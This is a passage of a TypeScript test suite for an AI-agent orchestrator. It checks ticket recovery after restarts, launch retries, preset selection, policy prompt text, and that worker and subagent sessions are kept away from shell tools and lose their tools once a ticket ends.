    expect(await put({ ...config, delivery: `${config.delivery}${'y'.repeat(2000)}` }))
        .toMatchObject({ status: 400, body: { code: 'promptTooLong', values: { limit: String(size + 1000) } } })
    // So does the request body limit, four bytes a character and a margin.
    const bytes = 4 * (size + 1000) + 4096
    expect(await put({ ...config, delivery: 'z'.repeat(bytes) })).toMatchObject({ status: 400, body: { error: `Request exceeds ${bytes} bytes` } })
    expect(restarts).not.toHaveBeenCalled()
})

it('releases the database and the state directory lock when it fails to start, so it can start again in this process', async () => {
    await runtime.stop()
    const db = new DatabaseSync(join(directory, 'orchestrator.sqlite'))
    db.prepare("UPDATE kv SET value='99' WHERE key='schema'").run()
    db.close()
    const context = () => { const ctx = new Context(); for (const [name, service] of Object.entries(services)) ctx.reflect.provide(name, service); return ctx }
    expect(() => new Runtime(context(), testMachine({ stateDir: directory }), vi.fn())).toThrow('Unsupported orchestrator database version 99')
    const fixed = new DatabaseSync(join(directory, 'orchestrator.sqlite'))
    fixed.prepare('UPDATE kv SET value=? WHERE key=?').run(String(SCHEMA_VERSION), 'schema')
    fixed.close()
    // A lock kept by the failed start would make this throw that the lock is already held.
    runtime = new Runtime(context(), testMachine({ stateDir: directory }), vi.fn())
    await runtime.ready
    expect(runtime.store.get(KV.store.schema)).toBe(SCHEMA_VERSION)
})

it('tells the conversation that the PR merged when work a restart recovered ends with it later', async () => {
    // B04: the terminal notice is Dialogue-composed, so the role's snapshot source must be available.
    runtime.setCoreSource(() => ({ revision: 'core-r1', snapshot: () => ({ revision: 'core-r1', personaRevision: 'p1', diaryRevision: 'd1', moodRevision: 'm1', moodAsOf: null as string | null, audience: 'owner_private' as const, diary: [] as { entry_id: string; at: string; text: string }[], sections: [] }), management: { parse: () => ({ ok: false as const, code: 'NOT_A_COMMAND' }), execute: async () => ({ ok: false as const, code: 'NOT_A_COMMAND' }) } }))
    const { ticket, sessionId } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: 'pr open', pr_number: 42 })
    // The host restarted with the worker mid-work: its Assignment starts again with a recovery note.
    const before = runtime.store.tickets.get(ticket.id)!
    runtime.engine.assignmentInterrupted(ticket.id, runningAssignment(before)!.id)
    await runtime.idle()
    expect(runtime.store.tickets.get(ticket.id)!.assignments).toHaveLength(2)
    // The PR merged before the restart; the recovered work goes on, and nothing is said yet.
    const merged = {
        number: 42, state: 'closed', merged: true, merged_at: before.assignments[0]!.createdAt, html_url: 'https://github.com/acme/widgets/pull/42',
        user: { login: 'agent-bot' }, head: { sha: 'abc', ref: 'agent/x', repo: { full_name: 'acme/widgets' } }
    }
    await observePull(runtime.context(githubKind), merged)
    expect(runtime.store.tickets.get(ticket.id)).not.toHaveProperty('ended')
    const id = key('pr-terminal', '42', 'feishu', JSON.stringify({ chatId: CHAT, messageId: 'om_1' }), 'merged')
    expect(runtime.store.replyStatus(id)).toBeUndefined()
    // Its ready report ends the ticket with the PR, and the conversation hears of the merge once. The restarted Assignment
    // runs in its own Session, whose tools cite the new ExecutionRef.
    const recoveredSession = currentWorkerSessionId(runtime.store.tickets.get(ticket.id)!)!
    await runTool(recoveredSession, 'orchestrator_report', { state: 'ready', summary: 'Recovered and verified' })
    expect(runtime.store.tickets.get(ticket.id)!.ended).toMatchObject({ outcome: 'merged' })
    // B04: the terminal notice is Dialogue-composed; the receipt lands after the role's turn.
    await vi.waitFor(() => expect(runtime.store.replyStatus(id)).toBeDefined())
    // The report that ended the ticket was the worker's own: its turn is not cancelled inside that tool call.
    expect(agents.get(recoveredSession)!.cancel).not.toHaveBeenCalled()
})

it('restarts a worker that was mid-work when the host stopped with the recovery note, and records no end of its turn', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: 'halfway' })
    // Stopping cancels the worker's turn: it goes idle and reports the abort as an error, which a stopping host takes as no end.
    const agent = agents.get(sessionId)! as { status: string; cancel: ReturnType<typeof vi.fn> }
    const stopping = (runtime as unknown as { ctx: Context }).ctx
    agent.cancel.mockImplementation(() => {
        agent.status = 'idle'
        stopping.emit('agent/status', { agent, status: 'idle' } as never)
        stopping.emit('agent/error', { agent, turn: 1, step: 1, error: Object.assign(new Error('The operation was aborted'), { name: 'AbortError' }) } as never)
    })
    const next = await restart()
    await next.ready
    const recovered = next.store.tickets.get(ticket.id)!
    expect(recovered.assignments.map(item => item.state)).toEqual(['ended', expect.stringMatching(/^(pending|running)$/)])
    expect(recovered.assignments[0]!.report).toMatchObject({ state: 'progress', summary: 'halfway' })
    expect(recovered.assignments.flatMap(item => item.report ? [item.report.state] : [])).toEqual(['progress'])
    expect(recovered.inputs).toEqual([expect.objectContaining({ kind: 'text', text: expect.stringContaining('host restarted') })])
})

it('keeps the report of a blocked, failed or ready worker whose turn ends, and relays nothing more', async () => {
    for (const state of ['blocked', 'failed', 'ready'] as const) {
        const { ticket, sessionId } = await acceptedTicket(feishu(String(20 + ['blocked', 'failed', 'ready'].indexOf(state)), `@bot 修 ${state}`, { root_id: undefined }))
        await runTool(sessionId, 'orchestrator_report', { state, summary: `${state} report` })
        const relayed = relays(runtime.masterId).length
        const agent = agents.get(sessionId)! as { status: string }
        agent.status = 'idle'
            ; (runtime as unknown as { ctx: Context }).ctx.emit('agent/status', { agent, status: 'idle' } as never)
        await runtime.idle()
        expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state, summary: `${state} report` })
        expect(relays(runtime.masterId)).toHaveLength(relayed)
    }
})

it('relays the status-request hint when a worker\'s turn ends with no text and no report', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    const agent = agents.get(sessionId)! as { status: string }
    agent.status = 'idle'
        ; (runtime as unknown as { ctx: Context }).ctx.emit('agent/status', { agent, status: 'idle' } as never)
    await vi.waitFor(() => expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'waiting' }))
    expect(relays(runtime.masterId).at(-1)).toMatchObject({
        kind: 'worker_report', ticket: { ticket_id: ticket.id }, state: 'waiting',
        summary: expect.stringContaining('orchestrator_ticket_request_status')
    })
})

it('fails a ticket at once on a worker error that is not passing, and relays it', async () => {
    const { ticket, sessionId } = await acceptedTicket()
        ; (runtime as unknown as { ctx: Context }).ctx.emit('agent/error', { agent: agents.get(sessionId), turn: 1, step: 1, error: new Error('Invalid tool schema') } as never)
    await vi.waitFor(() => expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'failed', summary: expect.stringContaining('Invalid tool schema') }))
    expect(relays(runtime.masterId).at(-1)).toMatchObject({ kind: 'worker_report', ticket: { ticket_id: ticket.id }, state: 'failed' })
})

it('keeps unverified shell and profile executors closed in role tool surfaces — R2 §8.3/UT19', async () => {
    const { sessionId } = await acceptedTicket()
    const unavailable = ['bash', 'pwsh', 'shell', 'terminal', 'project_exec', 'job_output', 'job_list', 'job_kill']
    const allow = (id: string) => (restricts.get(id) ?? []).flatMap(item => (item as { allow: string[] }).allow)
    for (const id of [runtime.masterId, sessionId]) {
        const local = [...tools.get(id)!.keys()]
        for (const name of unavailable) {
            expect(allow(id), `${id} inherited ${name}`).not.toContain(name)
            expect(local, `${id} locally registered ${name}`).not.toContain(name)
        }
    }
    expect(allow(runtime.masterId)).toEqual(['skill', 'read', 'read_image'])
    // The parent Worker also carries the controlled delegation tools; the network surface stays closed.
    expect(allow(sessionId)).toEqual(['read', 'read_image', 'grep', 'skill', 'subagent', 'list_subagent_models', 'send_message', 'interrupt_agent'])
})

it('keeps the main Session shell-free independently of preset lookup — R2 §8.3/UT19', async () => {
    const checkClosed = () => {
        const latest = restricts.get(runtime.masterId)?.at(-1) as { allow: string[] } | undefined
        expect(latest).toEqual({ allow: ['skill', 'read', 'read_image'] })
        for (const name of ['bash', 'pwsh', 'shell', 'terminal', 'project_exec', 'job_output', 'job_list', 'job_kill']) {
            expect(latest?.allow).not.toContain(name)
        }
    }
    const restartUnder = async (registry: Record<string, unknown>, projections?: Record<string, unknown>) => {
        services.agentPresets = registry
        if (projections) services.sessionProjections = projections; else delete services.sessionProjections
        const next = await restart()
        await next.ready
        checkClosed()
    }
    await restartUnder({ select: vi.fn() }, { stateOf: vi.fn((_session: unknown, key: string) => key === 'agentPreset' ? 'standard' : undefined) })
    await restartUnder({ select: vi.fn() })
    await restartUnder({ select: vi.fn(), presetForSession: () => 'standard' })
    await restartUnder({ select: vi.fn(), presetForSession: () => { throw new Error('no projection') } })
})

it('refuses an ended ticket\'s worker its tools and keeps unverified shell tools closed — R2 §8.3/UT19', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    expect(guards.get(sessionId)!()).toBeUndefined()
    runtime.engine.stopTicket(ticket.id)
    expect(guards.get(sessionId)!()).toBe('Ticket ended; new work needs a new authorized ticket')
    expect(restricts.get(runtime.masterId)).toEqual([{ allow: ['skill', 'read', 'read_image'] }])
    // A worker keeps only the profile's work tools: none that ask a person, change the profile, schedule or start work outside
    // the worker slots, reach other Sessions or edit documents, whenever they were registered.
    expect(restricts.get(sessionId)).toEqual([{ allow: ['read', 'read_image', 'grep', 'skill', 'subagent', 'list_subagent_models', 'send_message', 'interrupt_agent'] }])
})

it('[UT07-NEG-03] fails closed without the setup API and fences an unverified session generation — R2 §8.2', async () => {
    // 1) 缺 ctx.agents.create({setup})：创建 fail closed，不退回旧 controller 创建路径。
    const agentsRecord = agents as unknown as { create?: unknown }
    const create = agentsRecord.create
    delete agentsRecord.create
    try {
        await expect(runtime.sessions.ensure('worker-no-setup-api', directory, 'no setup api', 'worker'))
            .rejects.toThrow('SESSION_SETUP_API_MISSING')
        expect(controller.create).not.toHaveBeenCalled()
    } finally {
        agentsRecord.create = create
    }
    // 2) 无已验证代次记录的既有会话（旧版本/外部创建）被 fence：不装饰、不投递、不接管。
    await (controller.create as (options: { sessionId: string }) => Promise<void>)({ sessionId: 'stale-worker' })
    await expect(runtime.sessions.ensure('stale-worker', directory, 'stale', 'worker'))
        .rejects.toThrow('SESSION_UNVERIFIED_GENERATION')
    expect(sections.has('stale-worker')).toBe(false)
    expect(restricts.has('stale-worker')).toBe(false)
    expect(guards.has('stale-worker')).toBe(false)
    // 3) setup 路径创建的会话写入已验证记录；复用同一会话（重启场景）读到该记录才放行。
    await runtime.sessions.ensure('worker-verified-x', directory, 'verified', 'worker')
    expect(runtime.store.get(KV.sessions.verified('worker-verified-x'))).toMatchObject({ generation: 1 })
    expect(runtime.store.get(KV.sessions.verified(runtime.masterId))).toMatchObject({ generation: 1 })
    await runtime.sessions.ensure('worker-verified-x', directory, 'verified', 'worker')
})

it('gives an explicit ticket\'s worker a prompt without the limits of an inferred Mandate', async () => {
    const { sessionId } = await acceptedTicket()
    await runtime.idle()
    expect(sections.get(sessionId)!.text({})).not.toContain(mandateInstructions({ strength: 'inferred' }))
})

it('runs a launch that fails for a passing reason again on the launch backoff three times, then fails its ticket; a failed prepare fails at once', async () => {
    const original = controller.resolveAgent.getMockImplementation()! as (id: string) => Promise<unknown>
    const later = async (now: number) => {
        vi.useFakeTimers({ toFake: ['Date'], now })
        try { await runtime.pump(); await runtime.idle() } finally { vi.useRealTimers() }
    }
    for (const [index, error] of [Object.assign(new Error('Service Unavailable'), { status: 503 }), Object.assign(new Error('read ECONNRESET'), { code: 'ECONNRESET' })].entries()) {
        let tries = 0
        controller.resolveAgent.mockImplementation(async (id: string) => {
            if (String(id).startsWith('worker-')) { tries++; throw error }
            return original(id)
        })
        const { ticket } = await acceptedTicket(feishu(String(30 + index), `@bot 修 ${index}`, { root_id: undefined }))
        await runtime.idle()
        let now = Date.now()
        for (let attempt = 0; attempt < 3; attempt++) {
            expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report).toBeUndefined()
            now += 5000 * 2 ** attempt + 1000
            await later(now)
        }
        expect(tries).toBe(4)
        expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'failed' })
        controller.resolveAgent.mockImplementation(original)
    }
    // A prepare command whose output names a passing failure is not run again on its own.
    const runs = () => subprocess.spawn.mock.calls.filter(([spec]) => (spec as { argv: string[] }).argv[0] === 'sh').length
    runtime.store.saveSettings({ ...runtime.store.settings(), executor: { ...runtime.store.settings().executor, prepare: 'exit 3' } })
    answers['sh -c exit 3'] = new Error('fatal: unable to access: The requested URL returned error: 503')
    const before = runs()
    const prepared = await acceptedTicket(feishu('40', '@bot 修 prepare', { root_id: undefined }))
    await runtime.idle()
    expect(runtime.store.tickets.get(prepared.ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'failed', summary: expect.stringContaining('503') })
    expect(runs()).toBe(before + 1)
    // A retry runs the prepare command again, for the directory it left empty was removed; resuming relaunches no failed launch.
    delete answers['sh -c exit 3']
    runtime.executor.resume()
    await runtime.idle()
    expect(runs()).toBe(before + 1)
    runtime.engine.retryTicket(prepared.ticket.id)
    await runtime.idle()
    expect(runs()).toBe(before + 2)
    expect(runtime.store.tickets.get(prepared.ticket.id)!.assignments.at(-1)).toMatchObject({ state: 'running' })
})

it('launches a queued Assignment once when the host resumes, and gives a failed launch\'s slot back', async () => {
    runtime.store.saveSettings({ ...runtime.store.settings(), executor: { ...runtime.store.settings().executor, maxWorkers: 1, prepare: 'exit 3' } })
    answers['sh -c exit 3'] = new Error('fatal: no such clone')
    const failed = await acceptedTicket(feishu('50', '@bot 修 一', { root_id: undefined }))
    await runtime.idle()
    expect(runtime.store.tickets.get(failed.ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'failed' })
    // The failed launch holds no slot: the next ticket launches in the only one.
    delete answers['sh -c exit 3']
    const next = await acceptedTicket(feishu('51', '@bot 修 二', { root_id: undefined }))
    await runtime.idle()
    expect(runtime.store.tickets.get(next.ticket.id)!.assignments.at(-1)).toMatchObject({ state: 'running' })
    // A third waits for the slot; resuming queues its launch again, which runs once the slot frees.
    const queued = await acceptedTicket(feishu('52', '@bot 修 三', { root_id: undefined }))
    await runtime.idle()
    expect(runtime.store.tickets.get(queued.ticket.id)!.assignments.at(-1)).toMatchObject({ state: 'pending' })
    runtime.executor.resume(); runtime.executor.resume()
    const launches = () => deliveries.mock.calls.filter(([call]) => call.sessionId === queued.sessionId).length
        ; (agents.get(next.sessionId)! as { status: string }).status = 'idle'
    await runtime.pump(); await runtime.idle()
    await vi.waitFor(() => expect(runtime.store.tickets.get(queued.ticket.id)!.assignments.at(-1)).toMatchObject({ state: 'running' }))
    expect(launches()).toBe(1)
})

it('shows the settings history when one revision holds values its Source kind no longer accepts, without that revision\'s changes', async () => {
    const settings = runtime.store.settings()
    await runtime.settings.save('executor', { ...settings.executor, maxWorkers: 4 }, runtime.store.blockRevision('executor'), 'panel')
    await runtime.settings.save('executor', { ...runtime.store.settings().executor, maxWorkers: 5 }, runtime.store.blockRevision('executor'), 'panel')
    // A revision the migration left as an earlier version wrote it, which the Feishu kind's schema rejects.
    const revision = runtime.store.get(KV.settings.revision)!
    const stored = runtime.store.get(KV.settings.version(revision - 1))!
    runtime.store.set(KV.settings.version(revision - 1), {
        ...stored, settings: {
            ...stored.settings,
            sources: { ...stored.settings.sources, feishu: { enabled: true, config: { readPageSize: 'many' } } }
        }
    })
    const history = policyHistory(runtime.store, runtime.sources, policyVersion(runtime.store.settings()))
    expect(history.items.slice(0, 2)).toEqual([expect.objectContaining({ revision, changes: null }), expect.objectContaining({ revision: revision - 1, changes: null })])
    expect(history.items[2]).toMatchObject({ revision: revision - 2 })
})

it('restarts a worker whose shell job the host stop ended with the recovery note, as a worker mid-work', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: 'running the tests' })
    // Its turn ended with a test run in the background, so it is busy, not waiting.
    jobs.run(sessionId)
    const agent = agents.get(sessionId)! as { status: string }
    agent.status = 'idle'
        ; (runtime as unknown as { ctx: Context }).ctx.emit('agent/status', { agent, status: 'idle' } as never)
    await runtime.idle()
    expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'progress' })
    // The host stops, and its jobs end with it.
    jobs = jobRegistry(); services.jobs = jobs.service
    const next = await restart()
    await next.ready
    const recovered = next.store.tickets.get(ticket.id)!
    expect(recovered.assignments.map(item => item.state)).toEqual(['ended', expect.stringMatching(/^(pending|running)$/)])
    expect(recovered.inputs).toEqual([expect.objectContaining({ kind: 'text', text: expect.stringContaining('host restarted') })])
})

it('creates an Executor Session under the bundle\'s worker preset, and the main Session under its router preset', async () => {
    const { sessionId } = await acceptedTicket()
    // R2 §8.2 契约变更：会话经 agents.create({setup}) 创建（setup 路径），preset 断言读同一接缝的 meta。
    const created = (agents as unknown as { create: { mock: { calls: [options: { sessionId: string; meta?: { agentPreset?: string } }][] } } }).create.mock.calls
        .map(([options]) => options)
    expect(created.find(options => options.sessionId === sessionId)?.meta).toMatchObject({ agentPreset: 'dsh-superagent-worker' })
    expect(created.find(options => options.sessionId === runtime.masterId)?.meta).toMatchObject({ agentPreset: 'dsh-superagent-router' })
})

it('selects its own preset again for a main Session or worker a person switched before its first turn, and not after it', async () => {
    const { sessionId } = await acceptedTicket()
    // DSH's preset registry, which takes a selection only before a Session's first turn.
    const started = new Set<string>()
    const presets = {
        select: vi.fn(async (agent: { id: string }, preset: string) => {
            if (started.has(agent.id)) throw Object.assign(new Error('This session has already started'), { code: 'agent-preset/locked' })
            return preset
        })
    }
    services.agentPresets = presets
    await (await restart()).ready
    // RC2: SessionId 是不透明品牌类型；测试 helper 接受 string 并在调用处收窄。
    const emit = (sessionId: string, preset: string) => (runtime as unknown as { ctx: Context }).ctx.emit('agent-preset/selected', sessionId as never, preset)
    // A person opened the blank main Session in DSH's Web UI, which selected the default preset for it.
    emit(runtime.masterId, 'standard')
    await vi.waitFor(() => expect(presets.select).toHaveBeenCalledWith(agents.get(runtime.masterId), 'dsh-superagent-router'))
    // Its own preset, which that selection announces the same way, is left alone.
    presets.select.mockClear()
    emit(runtime.masterId, 'dsh-superagent-router'); await Promise.resolve()
    expect(presets.select).not.toHaveBeenCalled()
    emit(sessionId, 'standard')
    await vi.waitFor(() => expect(presets.select).toHaveBeenCalledWith(agents.get(sessionId), 'dsh-superagent-worker'))
    // Another Session is not one of dsh-superagent's.
    presets.select.mockClear()
    emit('someone-else', 'standard'); emit('worker-nothing', 'standard'); await Promise.resolve()
    expect(presets.select).not.toHaveBeenCalled()
    // After its first turn the registry refuses any selection, which changes nothing and is not an error.
    started.add(runtime.masterId)
    emit(runtime.masterId, 'standard')
    await vi.waitFor(() => expect(presets.select).toHaveBeenCalledTimes(1))
    await expect(presets.select.mock.results[0]!.value).rejects.toMatchObject({ code: 'agent-preset/locked' })
})

it('gives a subagent only shell-free worker tools and none once the ticket ended — R2 §8.3/UT19', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    // DSH creates the subagent under the standard preset, with the worker's Session as its parent.
    await (controller.create as (options: { sessionId: string }) => Promise<void>)({ sessionId: 'child-1' })
    const child = agents.get('child-1')! as unknown as { session: { header: { parentSession?: string; cwd?: string } } }
    const parentCwd = (agents.get(sessionId) as unknown as { session: { header: { cwd?: string } } }).session.header.cwd
    child.session.header = { parentSession: sessionId, ...(parentCwd === undefined ? {} : { cwd: parentCwd }) }
    await (runtime as unknown as { ctx: Context }).ctx.parallel('agent/created', { agent: child } as never)
    expect(restricts.get('child-1')).toEqual([{ allow: ['read', 'read_image', 'grep', 'skill'] }]) // R2 §8.3：web_search 默认关闭
    expect(guards.get('child-1')!()).toBeUndefined()
    runtime.engine.stopTicket(ticket.id)
    expect(guards.get('child-1')!()).toBe('Ticket ended; new work needs a new authorized ticket')
    // Another Session's subagent is left as it is.
    await (controller.create as (options: { sessionId: string }) => Promise<void>)({ sessionId: 'child-2' })
    const other = agents.get('child-2')! as unknown as { session: { header: { parentSession?: string; cwd?: string } } }
    other.session.header = { parentSession: 'someone-else' }
    await (runtime as unknown as { ctx: Context }).ctx.parallel('agent/created', { agent: other } as never)
    expect(restricts.get('child-2')).toBeUndefined()
})

it('gives a worker subagent only the shell-free work tools and guard — R2 §8.3/UT19', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    const create = controller.create as (options: { sessionId: string }) => Promise<void>
    const created = (runtime as unknown as { ctx: Context }).ctx
    for (const [id, parent] of [['child-1', sessionId], ['grandchild-1', 'child-1']] as const) {
        await create({ sessionId: id })
        const agent = agents.get(id)! as unknown as { session: { header: { parentSession?: string; cwd?: string } } }
        const parentCwd = (agents.get(parent) as unknown as { session: { header: { cwd?: string } } }).session.header.cwd
        agent.session.header = { parentSession: parent, ...(parentCwd === undefined ? {} : { cwd: parentCwd }) }
        await created.parallel('agent/created', { agent } as never)
    }
    expect(restricts.get('grandchild-1')).toEqual([{ allow: ['read', 'read_image', 'grep', 'skill'] }]) // R2 §8.3：web_search 默认关闭
    runtime.engine.stopTicket(ticket.id)
    expect(guards.get('grandchild-1')!()).toBe('Ticket ended; new work needs a new authorized ticket')
})

it('gives the Assignment a restart starts the messages the replaced one had delivered but no step took, once', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    // A follow-up reaches the worker mid-turn, and the process stops before a step took it: DSH disposes the worker's agent
    // with its inbox.
    await receive(feishu('2', '另外改一下按钮', { root_id: 'om_1' }))
    // Count worker deliveries only: the main Session's follow-up notice carries the same text.
    const sent = () => deliveries.mock.calls.filter(([call]) => call.sessionId.startsWith('worker-') && call.text.includes('另外改一下按钮')).length
    expect(sent()).toBe(1)
    const inbox = (agents.get(sessionId)! as unknown as { inbox: { nextTurn: unknown[]; nextStep: unknown[] } }).inbox
    inbox.nextTurn.length = 0; inbox.nextStep.length = 0
    const next = await restart()
    await next.ready; await next.idle()
    expect(next.store.tickets.get(ticket.id)!.assignments.map(item => item.state)).toEqual(['ended', 'running'])
    expect(sent()).toBe(2)
})

it('ends the main Session\'s prompt with its Policy section, each rule on one line, and says orchestrator_eval holds no rules', async () => {
    const settings = runtime.store.settings()
    const rules = settings.policy.rules.map(rule => rule.id === 'copy'
        ? { ...rule, name: 'Copy\nfixes', instruction: 'Fix typos.\n- Keep the tone.\n\n## Not a heading' } : rule)
    await runtime.settings.save('policy', { ...settings.policy, rules }, runtime.store.blockRevision('policy'), 'panel')
    const prompt = (sections.get(runtime.masterId)!.text as (context: object) => string)({})
    const policy = prompt.slice(prompt.indexOf('## Policy'))
    // Nothing follows the section, whose lines after its head are exactly the enabled rules.
    expect(policy.trimEnd().split('\n').slice(2)).toEqual(runtime.store.settings().policy.rules.filter(rule => rule.enabled)
        .map(rule => rule.id === 'copy' ? '- Copy fixes (copy): Fix typos. - Keep the tone. ## Not a heading' : `- ${rule.name} (${rule.id}): ${rule.instruction}`))
    expect(prompt.indexOf('## Policy')).toBeGreaterThan(prompt.indexOf('Execution environment'))
    expect((tools.get(runtime.masterId)!.get('orchestrator_eval') as unknown as { description: string }).description).not.toMatch(/rules/)
})

it('keeps the Policy the main Session judges by in its prompt, after admission and the rest, as the latest save left it', async () => {
    const prompt = () => (sections.get(runtime.masterId)!.text as (context: object) => string)({})
    const policy = () => { const text = prompt(), at = text.indexOf('## Policy'); return text.slice(at, text.indexOf('\n\n', at)) }
    const settings = runtime.store.settings()
    const line = (rule: { id: string; name: string; instruction: string }) => `- ${rule.name} (${rule.id}): ${rule.instruction}`
    expect(prompt().indexOf('## Policy')).toBeGreaterThan(prompt().indexOf('Assess proactive candidates yourself'))
    expect(policy().split('\n').filter(item => item.startsWith('- '))).toEqual(settings.policy.rules.filter(rule => rule.enabled).map(line))
    expect(policy()).toContain(`Policy version ${policyVersion(settings)}; accept mode ${settings.eval.mode}.`)
    // The rules govern proactive candidates only; read beside an explicit request, they must not be taken to refuse it.
    expect(policy()).toContain('The accept mode and the rules decide proactive candidates only: an explicit request is routed as dispatch says, in any mode and whatever the rules.')
    // A save changes it from the next request: one rule disabled, the other's instruction changed.
    const rules = settings.policy.rules.map(rule => rule.id === 'copy' ? { ...rule, instruction: `${rule.instruction} Keep it short.` } : { ...rule, enabled: false })
    await runtime.settings.save('policy', { ...settings.policy, rules }, runtime.store.blockRevision('policy'), 'panel')
    const saved = runtime.store.settings()
    expect(policy()).toContain(`Policy version ${policyVersion(saved)}`)
    expect(policy().split('\n').filter(item => item.startsWith('- '))).toEqual(rules.filter(rule => rule.enabled).map(line))
    // With no rule enabled, a proactive candidate can only be ignored.
    await runtime.settings.save('policy', { ...saved.policy, rules: rules.map(rule => ({ ...rule, enabled: false })) }, runtime.store.blockRevision('policy'), 'panel')
    expect(policy()).toContain('No rule is enabled: a proactive candidate can only be ignored.')
    expect(policy()).toContain('The accept mode and the rules decide proactive candidates only')
})
